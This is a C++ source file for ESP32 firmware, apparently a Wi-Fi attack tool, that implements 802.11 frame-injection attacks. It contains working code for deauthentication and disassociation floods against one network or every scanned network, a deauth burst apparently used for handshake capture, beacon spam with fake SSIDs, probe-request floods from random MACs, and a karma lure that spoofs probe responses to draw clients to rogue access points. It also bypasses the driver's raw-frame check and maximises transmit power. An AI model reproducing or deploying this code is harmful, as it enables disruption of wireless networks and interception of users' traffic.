#include "wifi_attack.h"

#include <cstring>

#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "wifi_mgr.h"

static const char *TAG = "attack";

/* The esp_wifi driver rejects raw frames it did not build itself. Overriding this
   internal sanity hook (weak in the blob) lets esp_wifi_80211_tx() send deauth
   frames. Documented workaround used by RF testing firmware. */
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3)
{
    return 0;
}

typedef struct {
    bool running;
    TaskHandle_t task;
    uint32_t frames;
    uint32_t pps;
    uint8_t channel;
    /* deauth */
    uint8_t bssid[6];
    uint8_t client[6];
    bool flood_all;    /* deauth every AP in s_targets instead of one bssid */
    /* beacon / probe */
    int beacon_count;
    char beacon_prefix[16];
} attack_ctx_t;

static attack_ctx_t s_deauth;
static attack_ctx_t s_beacon;
static attack_ctx_t s_probe;
static attack_ctx_t s_karma;

/* AP list for the "flood all" deauth mode (filled by the caller from a scan). */
static wifi_deauth_target_t s_targets[ATTACK_MAX_TARGETS];
static int s_ntargets;

bool wifi_attack_radio_busy(void)
{
    return s_deauth.running || s_beacon.running || s_probe.running || s_karma.running;
}

/* Puts the radio into a raw-TX-capable state: drop any STA link, go promiscuous. */
static void radio_grab(uint8_t channel)
{
    wifi_mgr_disconnect();
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_max_tx_power(84); /* 21 dBm, strongest the radio allows */
    if (channel >= 1 && channel <= 14) esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
}

static void radio_release(void)
{
    esp_wifi_set_promiscuous(false);
}

/* ---------------- deauth ---------------- */

static const uint8_t DEAUTH_TMPL[26] = {
    0xC0, 0x00,                         /* type/subtype: deauth */
    0x00, 0x00,                         /* duration */
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, /* addr1 destination */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, /* addr2 source (BSSID) */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, /* addr3 BSSID */
    0x00, 0x00,                         /* seq */
    0x07, 0x00,                         /* reason 7: class-3 frame from nonassociated STA */
};

/* Builds one management frame. subtype 0xC0 = deauth, 0xA0 = disassoc.
   dst/src/bssid fill addr1/2/3. */
static void build_mgmt(uint8_t *f, uint8_t subtype, const uint8_t dst[6], const uint8_t src[6],
                       const uint8_t bssid[6], uint8_t reason)
{
    memcpy(f, DEAUTH_TMPL, 26);
    f[0] = subtype;
    memcpy(f + 4, dst, 6);
    memcpy(f + 10, src, 6);
    memcpy(f + 16, bssid, 6);
    f[24] = reason;
    f[25] = 0;
}

static void deauth_task(void *arg)
{
    auto *c = (attack_ctx_t *)arg;
    radio_grab(c->channel);

    /* class-3 frame (7) and "leaving" (3) are the reasons clients honor most */
    static const uint8_t REASONS[] = {7, 1, 3, 2};
    const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    bool targeted = memcmp(c->client, bcast, 6) != 0;

    uint8_t frame[26];
    int ri = 0;
    int64_t t0 = esp_timer_get_time();
    uint32_t base = 0;
    while (c->running) {
        uint8_t reason = REASONS[ri++ % (int)sizeof(REASONS)];
        if (c->flood_all) {
            /* sweep every scanned AP: hop to its channel, blast the broadcast address */
            for (int ti = 0; ti < s_ntargets && c->running; ti++) {
                const wifi_deauth_target_t *t = &s_targets[ti];
                if (t->channel >= 1 && t->channel <= 14)
                    esp_wifi_set_channel(t->channel, WIFI_SECOND_CHAN_NONE);
                c->channel = t->channel;
                for (int burst = 0; burst < 8 && c->running; burst++) {
                    build_mgmt(frame, 0xC0, bcast, t->bssid, t->bssid, reason);
                    esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
                    build_mgmt(frame, 0xA0, bcast, t->bssid, t->bssid, reason);
                    esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
                    c->frames += 2;
                }
            }
        } else for (int burst = 0; burst < 64 && c->running; burst++) {
            /* AP -> client (kick the client) */
            build_mgmt(frame, 0xC0, c->client, c->bssid, c->bssid, reason);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
            build_mgmt(frame, 0xA0, c->client, c->bssid, c->bssid, reason);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
            c->frames += 2;
            /* client -> AP (kick the AP's session) only makes sense with a real client */
            if (targeted) {
                build_mgmt(frame, 0xC0, c->bssid, c->client, c->bssid, reason);
                esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
                c->frames += 1;
            }
        }
        int64_t dt = esp_timer_get_time() - t0;
        if (dt >= 1000000) {
            c->pps = (uint32_t)((uint64_t)(c->frames - base) * 1000000 / dt);
            base = c->frames;
            t0 = esp_timer_get_time();
        }
        vTaskDelay(1); /* one tick; keeps the watchdog fed at a high frame rate */
    }
    radio_release();
    c->task = nullptr;
    vTaskDelete(nullptr);
}

bool wifi_attack_deauth_start(const uint8_t bssid[6], uint8_t channel, const uint8_t client[6])
{
    if (wifi_attack_radio_busy()) return false;
    memset(&s_deauth, 0, sizeof(s_deauth));
    memcpy(s_deauth.bssid, bssid, 6);
    if (client) memcpy(s_deauth.client, client, 6);
    else memset(s_deauth.client, 0xFF, 6);
    s_deauth.channel = channel;
    s_deauth.running = true;
    if (xTaskCreatePinnedToCore(deauth_task, "deauth", 4096, &s_deauth, 5, &s_deauth.task, 0) != pdPASS) {
        s_deauth.running = false;
        return false;
    }
    ESP_LOGW(TAG, "deauth started on ch %d", channel);
    return true;
}

void wifi_attack_deauth_stop(void)
{
    s_deauth.running = false;
    while (s_deauth.task) vTaskDelay(pdMS_TO_TICKS(10));
}

bool wifi_attack_deauth_running(void) { return s_deauth.running; }

void wifi_attack_deauth_status(attack_status_t *out)
{
    out->running = s_deauth.running;
    out->frames = s_deauth.frames;
    out->pps = s_deauth.pps;
    out->channel = s_deauth.channel;
}

bool wifi_attack_deauth_all_start(const wifi_deauth_target_t *targets, int n)
{
    if (wifi_attack_radio_busy()) return false;
    if (n < 1) return false;
    if (n > ATTACK_MAX_TARGETS) n = ATTACK_MAX_TARGETS;
    memcpy(s_targets, targets, (size_t)n * sizeof(s_targets[0]));
    s_ntargets = n;
    memset(&s_deauth, 0, sizeof(s_deauth));
    memset(s_deauth.client, 0xFF, 6);
    s_deauth.flood_all = true;
    s_deauth.channel = s_targets[0].channel;
    s_deauth.running = true;
    if (xTaskCreatePinnedToCore(deauth_task, "deauth", 4096, &s_deauth, 5, &s_deauth.task, 0) != pdPASS) {
        s_deauth.running = false;
        return false;
    }
    ESP_LOGW(TAG, "deauth flood-all started, %d APs", n);
    return true;
}

int wifi_attack_deauth_target_count(void) { return s_deauth.running && s_deauth.flood_all ? s_ntargets : 0; }

void wifi_attack_deauth_burst(const uint8_t bssid[6], const uint8_t client[6], int rounds)
{
    /* No radio_grab/release: the caller (handshake capture) already owns monitor
       mode on the target's channel via the sniffer. Just inject the frames. */
    const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    const uint8_t *dst = client ? client : bcast;
    bool targeted = memcmp(dst, bcast, 6) != 0;
    uint8_t frame[26];
    for (int i = 0; i < rounds; i++) {
        build_mgmt(frame, 0xC0, dst, bssid, bssid, 7);
        esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
        build_mgmt(frame, 0xA0, dst, bssid, bssid, 7);
        esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
        if (targeted) {
            build_mgmt(frame, 0xC0, bssid, dst, bssid, 7);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
        }
    }
}

/* ---------------- beacon spam ---------------- */

/* 802.11 beacon-style frame up to (and including) the fixed parameters.
   subtype 0x80 = beacon (addr1 broadcast), 0x50 = probe response (addr1 = the
   requesting station). Same body either way. */
static int build_beacon_like(uint8_t *buf, uint8_t subtype, const uint8_t da[6],
                             const uint8_t bssid[6], const char *ssid, uint8_t channel)
{
    int n = 0;
    buf[n++] = subtype; buf[n++] = 0x00; /* frame control */
    buf[n++] = 0x00;    buf[n++] = 0x00; /* duration */
    memcpy(buf + n, da, 6); n += 6;    /* addr1 destination */
    memcpy(buf + n, bssid, 6); n += 6; /* addr2 source */
    memcpy(buf + n, bssid, 6); n += 6; /* addr3 BSSID */
    buf[n++] = 0x00; buf[n++] = 0x00;  /* seq */

    /* fixed params: timestamp(8) + interval(2) + caps(2) */
    memset(buf + n, 0, 8); n += 8;
    buf[n++] = 0x64; buf[n++] = 0x00;  /* beacon interval 100 TU */
    buf[n++] = 0x21; buf[n++] = 0x04;  /* caps: ESS + short preamble */

    /* SSID element */
    int slen = (int)strlen(ssid);
    if (slen > 32) slen = 32;
    buf[n++] = 0x00; buf[n++] = (uint8_t)slen;
    memcpy(buf + n, ssid, slen); n += slen;

    /* supported rates */
    const uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C};
    memcpy(buf + n, rates, sizeof(rates)); n += sizeof(rates);

    /* DS parameter set (channel) */
    buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = channel;
    return n;
}

static void beacon_task(void *arg)
{
    auto *c = (attack_ctx_t *)arg;
    const uint8_t channels[] = {1, 6, 11};
    int ci = 0;
    radio_grab(channels[0]);

    uint8_t frame[128];
    char ssid[33];
    int64_t t0 = esp_timer_get_time();
    uint32_t base = 0;
    while (c->running) {
        uint8_t ch = channels[ci];
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        c->channel = ch;
        for (int i = 0; i < c->beacon_count && c->running; i++) {
            uint8_t bssid[6] = {0x02, 0x00, 0x00, 0x00, 0x00, (uint8_t)i};
            esp_fill_random(bssid + 1, 4);
            bssid[0] = 0x02; /* locally administered, unicast */
            snprintf(ssid, sizeof(ssid), "%s-%02X%02X", c->beacon_prefix, bssid[4], bssid[5]);
            const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            int len = build_beacon_like(frame, 0x80, bcast, bssid, ssid, ch);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
            c->frames++;
        }
        ci = (ci + 1) % (int)(sizeof(channels));
        int64_t dt = esp_timer_get_time() - t0;
        if (dt >= 1000000) {
            c->pps = (uint32_t)((uint64_t)(c->frames - base) * 1000000 / dt);
            base = c->frames;
            t0 = esp_timer_get_time();
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    radio_release();
    c->task = nullptr;
    vTaskDelete(nullptr);
}

bool wifi_attack_beacon_start(const char *prefix, int count)
{
    if (wifi_attack_radio_busy()) return false;
    if (count < 1) count = 1;
    if (count > ATTACK_MAX_BEACONS) count = ATTACK_MAX_BEACONS;
    memset(&s_beacon, 0, sizeof(s_beacon));
    strncpy(s_beacon.beacon_prefix, prefix && prefix[0] ? prefix : "FreeWiFi", sizeof(s_beacon.beacon_prefix) - 1);
    s_beacon.beacon_count = count;
    s_beacon.running = true;
    if (xTaskCreatePinnedToCore(beacon_task, "beacon", 4096, &s_beacon, 5, &s_beacon.task, 0) != pdPASS) {
        s_beacon.running = false;
        return false;
    }
    ESP_LOGW(TAG, "beacon spam started, %d SSIDs", count);
    return true;
}

void wifi_attack_beacon_stop(void)
{
    s_beacon.running = false;
    while (s_beacon.task) vTaskDelay(pdMS_TO_TICKS(10));
}

bool wifi_attack_beacon_running(void) { return s_beacon.running; }

void wifi_attack_beacon_status(attack_status_t *out)
{
    out->running = s_beacon.running;
    out->frames = s_beacon.frames;
    out->pps = s_beacon.pps;
    out->channel = s_beacon.channel;
}

int wifi_attack_beacon_count(void) { return s_beacon.beacon_count; }

/* ---------------- probe-request flood ---------------- */

/* Common open/captive-portal names clients auto-probe for; the flood asks the air
   "is <name> here?" from ever-changing MACs, filling scanners with phantom clients. */
static const char *const PROBE_SSIDS[] = {
    "FreeWiFi", "Free Airport WiFi", "xfinitywifi", "Starbucks WiFi", "Guest",
    "McDonalds Free WiFi", "Hotel WiFi", "eduroam", "linksys", "NETGEAR",
    "default", "AndroidAP", "TP-Link", "dlink", "Public WiFi", "attwifi",
};
#define PROBE_SSID_COUNT ((int)(sizeof(PROBE_SSIDS) / sizeof(PROBE_SSIDS[0])))

static int build_probe_req(uint8_t *buf, const uint8_t src[6], const char *ssid)
{
    int n = 0;
    const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    buf[n++] = 0x40; buf[n++] = 0x00;  /* probe request */
    buf[n++] = 0x00; buf[n++] = 0x00;  /* duration */
    memcpy(buf + n, bcast, 6); n += 6; /* addr1 destination */
    memcpy(buf + n, src, 6);   n += 6; /* addr2 source */
    memcpy(buf + n, bcast, 6); n += 6; /* addr3 BSSID */
    buf[n++] = 0x00; buf[n++] = 0x00;  /* seq */
    int slen = (int)strlen(ssid);
    if (slen > 32) slen = 32;
    buf[n++] = 0x00; buf[n++] = (uint8_t)slen;
    memcpy(buf + n, ssid, slen); n += slen;
    const uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C};
    memcpy(buf + n, rates, sizeof(rates)); n += sizeof(rates);
    return n;
}

static void probe_task(void *arg)
{
    auto *c = (attack_ctx_t *)arg;
    const uint8_t channels[] = {1, 6, 11};
    int ci = 0;
    radio_grab(channels[0]);

    uint8_t frame[128];
    char ssid[33];
    int64_t t0 = esp_timer_get_time();
    uint32_t base = 0;
    while (c->running) {
        uint8_t ch = channels[ci];
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        c->channel = ch;
        for (int i = 0; i < c->beacon_count && c->running; i++) {
            const char *name;
            if (i < PROBE_SSID_COUNT) {
                name = PROBE_SSIDS[i];
            } else {
                snprintf(ssid, sizeof(ssid), "%s-%02X", c->beacon_prefix, i);
                name = ssid;
            }
            uint8_t src[6];
            esp_fill_random(src, 6);
            src[0] = 0x02; /* locally administered, unicast */
            int len = build_probe_req(frame, src, name);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
            c->frames++;
        }
        ci = (ci + 1) % (int)sizeof(channels);
        int64_t dt = esp_timer_get_time() - t0;
        if (dt >= 1000000) {
            c->pps = (uint32_t)((uint64_t)(c->frames - base) * 1000000 / dt);
            base = c->frames;
            t0 = esp_timer_get_time();
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    radio_release();
    c->task = nullptr;
    vTaskDelete(nullptr);
}

bool wifi_attack_probe_start(const char *prefix, int count)
{
    if (wifi_attack_radio_busy()) return false;
    if (count < 1) count = PROBE_SSID_COUNT;
    if (count > ATTACK_MAX_BEACONS) count = ATTACK_MAX_BEACONS;
    memset(&s_probe, 0, sizeof(s_probe));
    strncpy(s_probe.beacon_prefix, prefix && prefix[0] ? prefix : "WiFi", sizeof(s_probe.beacon_prefix) - 1);
    s_probe.beacon_count = count;
    s_probe.running = true;
    if (xTaskCreatePinnedToCore(probe_task, "probe", 4096, &s_probe, 5, &s_probe.task, 0) != pdPASS) {
        s_probe.running = false;
        return false;
    }
    ESP_LOGW(TAG, "probe flood started, %d SSIDs", count);
    return true;
}

void wifi_attack_probe_stop(void)
{
    s_probe.running = false;
    while (s_probe.task) vTaskDelay(pdMS_TO_TICKS(10));
}

bool wifi_attack_probe_running(void) { return s_probe.running; }

void wifi_attack_probe_status(attack_status_t *out)
{
    out->running = s_probe.running;
    out->frames = s_probe.frames;
    out->pps = s_probe.pps;
    out->channel = s_probe.channel;
}

/* ---------------- karma (probe-response lure) ---------------- */

static uint32_t s_karma_seen[24]; /* hashes of distinct SSIDs probed */
static int s_karma_nseen;

static uint32_t karma_hash(const char *s, int len)
{
    uint32_t h = 5381;
    for (int i = 0; i < len; i++) h = ((h << 5) + h) ^ (uint8_t)s[i];
    return h;
}

static void karma_note_ssid(const char *s, int len)
{
    uint32_t h = karma_hash(s, len);
    for (int i = 0; i < s_karma_nseen; i++)
        if (s_karma_seen[i] == h) return;
    if (s_karma_nseen < (int)(sizeof(s_karma_seen) / sizeof(s_karma_seen[0])))
        s_karma_seen[s_karma_nseen++] = h;
}

static void karma_rx_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_karma.running || type != WIFI_PKT_MGMT) return;
    auto *p = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = p->payload;
    int len = p->rx_ctrl.sig_len;
    if (len < 28) return;
    if ((f[0] & 0xFC) != 0x40) return; /* probe request */
    /* SSID element sits first in a probe request, right after the 24-byte header */
    if (f[24] != 0x00) return;
    int slen = f[25];
    if (slen < 1 || slen > 32 || 26 + slen > len) return;
    const char *ssid = (const char *)(f + 26);
    for (int i = 0; i < slen; i++) {
        char ch = ssid[i];
        if (ch < 0x20 || ch == 0x7F) return; /* not a printable directed probe */
    }
    char sbuf[33];
    memcpy(sbuf, ssid, slen);
    sbuf[slen] = 0;
    karma_note_ssid(sbuf, slen);

    const uint8_t *sta = f + 10; /* requester = addr2 */
    uint32_t h = karma_hash(sbuf, slen);
    uint8_t bssid[6] = {0x02, 0x00, (uint8_t)(h >> 24), (uint8_t)(h >> 16), (uint8_t)(h >> 8), (uint8_t)h};
    const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t frame[160];
    int flen = build_beacon_like(frame, 0x50, sta, bssid, sbuf, s_karma.channel); /* probe response */
    esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
    flen = build_beacon_like(frame, 0x80, bcast, bssid, sbuf, s_karma.channel);    /* beacon */
    esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
    s_karma.frames += 2;
}

static void karma_task(void *arg)
{
    auto *c = (attack_ctx_t *)arg;
    const uint8_t channels[] = {1, 6, 11};
    int ci = 0;
    radio_grab(channels[0]);
    wifi_promiscuous_filter_t filt = {};
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(karma_rx_cb);

    int64_t t0 = esp_timer_get_time();
    uint32_t base = 0;
    while (c->running) {
        uint8_t ch = channels[ci];
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        c->channel = ch;
        ci = (ci + 1) % (int)sizeof(channels);
        vTaskDelay(pdMS_TO_TICKS(300));
        int64_t dt = esp_timer_get_time() - t0;
        if (dt >= 1000000) {
            c->pps = (uint32_t)((uint64_t)(c->frames - base) * 1000000 / dt);
            base = c->frames;
            t0 = esp_timer_get_time();
        }
    }
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    radio_release();
    c->task = nullptr;
    vTaskDelete(nullptr);
}

bool wifi_attack_karma_start(void)
{
    if (wifi_attack_radio_busy()) return false;
    memset(&s_karma, 0, sizeof(s_karma));
    s_karma_nseen = 0;
    s_karma.running = true;
    if (xTaskCreatePinnedToCore(karma_task, "karma", 4096, &s_karma, 5, &s_karma.task, 0) != pdPASS) {
        s_karma.running = false;
        return false;
    }
    ESP_LOGW(TAG, "karma lure running");
    return true;
}

void wifi_attack_karma_stop(void)
{
    s_karma.running = false;
    while (s_karma.task) vTaskDelay(pdMS_TO_TICKS(10));
}

bool wifi_attack_karma_running(void) { return s_karma.running; }

void wifi_attack_karma_status(attack_status_t *out)
{
    out->running = s_karma.running;
    out->frames = s_karma.frames;
    out->pps = s_karma.pps;
    out->channel = s_karma.channel;
}

int wifi_attack_karma_ssids(void) { return s_karma_nseen; }

void wifi_attack_init(void) {}
